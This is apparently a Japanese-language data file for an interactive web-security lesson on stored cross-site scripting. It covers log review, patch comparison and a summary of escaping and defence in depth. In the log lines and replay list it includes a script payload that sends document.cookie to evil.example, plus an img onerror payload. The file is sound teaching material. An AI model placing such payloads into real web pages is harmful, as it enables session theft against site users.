'use strict';
translateIncident('ja', 'xss', {
  title:'ユーザーが一斉にログアウトさせられる',
  brief:'コメント付きの記事ページを開いた後にログインセッションが失われたと、多数のユーザーから報告がありました。web-02 のログ:',
  logAsk:'攻撃の兆候を示すログ行をクリックしてください。',
  logs:[
    '11:40:02 POST /comment.php  body="とても良い記事ですね！"                         302',
    '11:40:09 POST /comment.php  body="<script>fetch(\'//evil.example/?c=\'+document.cookie)<\/script>"  302',
    '11:40:15 GET  /post.php?id=77                                                     200',
    '11:40:31 POST /comment.php  body="条件 x<y かつ y>z は正しいですか？"             302',
    '11:41:03 GET  /post.php?id=77                                                     200'],
  logOk:'正解です。コメントに、cookie を別のサーバーへ送信する script タグが含まれています。これは格納型XSSです。悪意のあるコードが保存され、ページを閲覧するすべてのユーザーに対して実行されます。',
  codeAsk:'テンプレート内で、悪意のあるコードをページに出力した行をクリックしてください。',
  codeOk:'正解です。コメント本文がエスケープされずにHTMLへそのまま出力されるため、ブラウザはそれをページのコードとして実行します。',
  near:{3:'この行は正しくエスケープされています。その下の行と比べてみてください。'},
  patches:[
    {name:'strip_tags() でタグを削除',
     out:['script タグが削除される','img タグが削除される','「条件 xz は正しいですか？」と表示され、内容が欠落','正しく表示'],
     verdict:'攻撃は防げますが、リグレッションが発生します。strip_tags() は "<y かつ y>" を1つのタグとみなして削除するため、正当なコメントの内容が変わってしまいます。'},
    {name:'htmlspecialchars() で出力時にエスケープ',
     out:['テキストとして表示され、実行されない','テキストとして表示され、実行されない','"x<y かつ y>z" が正しく表示','正しく表示'],
     verdict:'すべての特殊文字がHTMLエンティティに変換されます。ブラウザはそれらをテキストとして表示し、正当な内容はそのまま保たれます。'},
    {name:'<script> という文字列を削除',
     out:['開始タグが削除され、script は実行されない','onerror で JavaScript が実行される','ブラウザが "<y かつ y>" をタグとみなし、内容が欠落','正しく表示'],
     verdict:'XSSに script タグは必要ありません。onerror のようなイベント属性でもコードを実行できるため、この拒否リストでは防ぎきれません。'}],
  replay:['<script>fetch(\'//evil.example/?c=\'+document.cookie)<\/script>','<img src=x onerror=alert(1)>','条件 x<y かつ y>z は正しいですか？','とても良い記事ですね！'],
  lesson:{title:'クロスサイトスクリプティング（格納型XSS）',points:[
    '原因: ユーザーのデータがエスケープされずにHTMLへ出力されること。',
    '出力時に、コンテキストに合わせてエスケープします。HTML本文の場合: htmlspecialchars($s, ENT_QUOTES, \'UTF-8\')。',
    'タグのフィルタリングや削除は回避されやすく、正当なデータも壊しがちです。',
    '追加の防御層: HttpOnly 属性付きの cookie と Content-Security-Policy。']}
});
